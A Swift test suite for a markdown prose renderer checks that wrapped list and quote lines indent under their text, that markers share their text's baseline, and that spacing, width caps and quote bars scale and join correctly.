/// Wrapped list items and quote lines start under their text, not at the left edge (#555).
@Suite(.timeLimit(.minutes(1))) @MainActor struct ProseRowsTests {
    nonisolated private static let words = String(repeating: "wrapping words ", count: 12)

    /// For each pixel row of `view` drawn at scale 1, the leftmost covered x at or past `from` (nil: none).
    private func leftEdges(_ view: some View, from: Int) throws -> [Int?] {
        let renderer = ImageRenderer(content: view.environment(\.colorScheme, .light))
        renderer.scale = 1
        let image = try #require(renderer.cgImage)
        let width = image.width, height = image.height
        var pixels = [UInt8](repeating: 0, count: width * height * 4)
        let drawn = pixels.withUnsafeMutableBytes { buffer -> Bool in
            guard let context = CGContext(
                data: buffer.baseAddress, width: width, height: height, bitsPerComponent: 8, bytesPerRow: width * 4,
                space: CGColorSpaceCreateDeviceRGB(), bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
            ) else { return false }
            context.draw(image, in: CGRect(x: 0, y: 0, width: width, height: height))
            return true
        }
        try #require(drawn)
        // Row 0 of the buffer is the image's top.
        return (0..<height).map { y in (from..<width).first { pixels[(y * width + $0) * 4 + 3] > 0 } }
    }

    private func lastRow(_ text: String) throws -> ProseRow {
        guard case .prose(let rows)? = AgentMarkdown.parse(text, imageScheme: nil).last, let row = rows.last else {
            throw CancellationError()
        }
        return row
    }

    @Test(arguments: [
        "- " + words,
        "1. " + words,
        "- [ ] " + words,
        "- parent\n  - " + words,
        "> " + words,
        "> - " + words,
    ])
    func wrappedLinesStartUnderTheText(text: String) throws {
        let row = try lastRow(text)
        let textX = Int(row.textX)
        // Past the quote bar, if any.
        let from = row.quoteBar.map { Int($0 + AgentMarkdown.quoteBarWidth) + 1 } ?? 0
        let edges = try leftEdges(ProseRows(rows: [row]).frame(width: 260).fixedSize(horizontal: false, vertical: true), from: from)
        let firstLine = 18
        try #require(edges.count > firstLine * 2, "the row did not wrap: \(edges.count) pt high")
        let later = edges.dropFirst(firstLine + 4).compactMap { $0 }
        try #require(!later.isEmpty)
        #expect(later.min()! >= textX - 1, "wrapped line at x \(later.min()!), text at \(textX)")
        let first = edges.prefix(firstLine).compactMap { $0 }
        if row.marker != nil {
            #expect(first.min()! < textX - Int(AgentMarkdown.markerGap) + 1, "no marker left of the text: \(first.min()!)")
        } else {
            #expect(first.min()! >= textX - 1)
        }
    }

    /// Topmost covered y within columns `xs` of `view` (scale 1).
    private func top(_ view: some View, columns xs: Range<Int>) throws -> Int? {
        let renderer = ImageRenderer(content: view.environment(\.colorScheme, .light))
        renderer.scale = 1
        let image = try #require(renderer.cgImage)
        let width = image.width, height = image.height
        var pixels = [UInt8](repeating: 0, count: width * height * 4)
        _ = pixels.withUnsafeMutableBytes { buffer in
            CGContext(data: buffer.baseAddress, width: width, height: height, bitsPerComponent: 8, bytesPerRow: width * 4,
                      space: CGColorSpaceCreateDeviceRGB(), bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue)?
                .draw(image, in: CGRect(x: 0, y: 0, width: width, height: height))
        }
        return (0..<height).first { y in xs.contains { $0 < width && pixels[(y * width + $0) * 4 + 3] > 0 } }
    }

    /// The marker sits on its item's first line: the digit "1" as marker and as text starts at the same height.
    @Test func theMarkerSharesItsTextsBaseline() throws {
        let row = try lastRow("1. 1.5 same")
        let view = ProseRows(rows: [row]).frame(width: 260).fixedSize(horizontal: false, vertical: true)
        let column = Int(row.markerColumn)
        let marker = try #require(try top(view, columns: 0..<column))
        let text = try #require(try top(view, columns: column..<(column + 12)))
        #expect(abs(marker - text) <= 1, "marker top \(marker), text top \(text)")
    }

    /// Widths are designed at the platform's body size and scale with it (Dynamic Type, iOS's 17 pt body), so a
    /// marker never outgrows its column.
    @Test func rowWidthsScaleWithTheBodySize() {
        #expect(ProseRows.scale(bodySize: AgentMarkdown.markerDesignBodySize) == 1)
        #expect(ProseRows.scale(bodySize: AgentMarkdown.markerDesignBodySize * 2) == 2)
        #expect(ProseRows.scale(bodySize: 1) == 1, "never narrower than designed")
    }

    /// A list of hundreds of items is hundreds of rows, each laid out (a single `Text` of that many parts once laid
    /// out as one empty line).
    @Test func aLongListLaysOutEveryItem() throws {
        let rows = try #require({ () -> [ProseRow]? in
            guard case .prose(let rows)? = AgentMarkdown.parse((0..<400).map { "- `item-\($0)` **plugin**" }.joined(separator: "\n"),
                                                             imageScheme: nil).first else { return nil }
            return rows
        }())
        #expect(rows.count == 400)
        let host = NSHostingView(rootView: ProseRows(rows: rows).frame(width: 700))
        host.layoutSubtreeIfNeeded()
        let item = ProseRows.space(above: 1, in: rows)
        #expect(host.fittingSize.height >= 400 * (16 + item) - item)
    }

    @Test func aRowsSpaceAboveIsAGapOrItemSpacing() {
        let rows = [ProseRow(AttributedString("a")), ProseRow(AttributedString("b"), marker: "•", markerColumn: 20, gap: true),
                    ProseRow(AttributedString("c"), marker: "•", markerColumn: 20)]
        let body = TranscriptType.defaultBodySize
        #expect(rows.indices.map { ProseRows.space(above: $0, in: rows) }
            == [0, TranscriptType.space(.paragraph, bodySize: body), TranscriptType.space(.item, bodySize: body)])
    }

    /// A row gap next to a heading is the heading's: larger above it, smaller below (#660).
    @Test func aRowGapNextToAHeadingIsTheHeadings() {
        var heading = AttributedString("Title")
        heading[HeadingKey.self] = 2
        let rows = [ProseRow(AttributedString("a"), marker: "•", markerColumn: 20), ProseRow(heading, gap: true),
                    ProseRow(AttributedString("b"), marker: "•", markerColumn: 20, gap: true)]
        let body = TranscriptType.defaultBodySize
        #expect(ProseRows.space(above: 1, in: rows) == TranscriptType.space(.beforeHeading, bodySize: body))
        #expect(ProseRows.space(above: 2, in: rows) == TranscriptType.space(.afterHeading, bodySize: body))
        #expect(ProseRows.space(above: 1, in: rows, bodySize: 21) == TranscriptType.space(.beforeHeading, bodySize: 21))
    }

    /// Prose stops at its readable width however wide the row (#660).
    @Test func proseStopsAtItsWidthCap() {
        let rows = [ProseRow(AttributedString(String(repeating: "readable words ", count: 80)))]
        func height(_ view: some View) -> Double {
            let host = NSHostingView(rootView: view.fixedSize(horizontal: false, vertical: true))
            host.layoutSubtreeIfNeeded()
            return host.fittingSize.height
        }
        let cap = TranscriptType.proseWidth(bodySize: TranscriptType.defaultBodySize)
        let atCap = height(ProseText(prose: rows[0].text).frame(width: cap))
        let wide = height(ProseText(prose: rows[0].text).frame(width: 1000))
        #expect(abs(height(ProseRows(rows: rows).frame(width: 1000).environment(\.capsProseWidth, true)) - atCap) < 0.5,
                "wrapped at the row, not the cap")
        // A document preview (no cap) fills its pane.
        #expect(abs(height(ProseRows(rows: rows).frame(width: 1000)) - wide) < 0.5)
        #expect(wide < atCap)
    }

    /// Gaps and line spacing come from the body size the text is drawn for (Dynamic Type on iOS), not the parse.
    @Test func gapsAndLineSpacingScaleWithTheBodySize() throws {
        guard case .prose(let rows)? = AgentMarkdown.parse("one\n\n# Two\n\nthree four five", imageScheme: nil).first else {
            throw CancellationError()
        }
        func height(_ bodySize: Double) -> Double {
            let host = NSHostingView(rootView: ProseText(prose: rows[0].text, bodySize: bodySize).frame(width: 600)
                .fixedSize(horizontal: false, vertical: true))
            host.layoutSubtreeIfNeeded()
            return host.fittingSize.height
        }
        #expect(height(21) > height(14) + 10)
    }

    /// Rows of one quote draw one unbroken bar: it covers the space above a row whose row above has the same bar.
    @Test func theQuoteBarSpansTheSpaceBetweenItsRows() {
        let rows = [ProseRow(AttributedString("a")), ProseRow(AttributedString("q"), leading: 12, quoteBar: 0, gap: true),
                    ProseRow(AttributedString("r"), leading: 12, marker: "•", markerColumn: 20, quoteBar: 0, gap: true),
                    ProseRow(AttributedString("s"), leading: 32, quoteBar: 20, gap: true)]
        #expect(rows.indices.map { ProseRows.barJoinsAbove($0, in: rows) } == [false, false, true, false])
    }
}
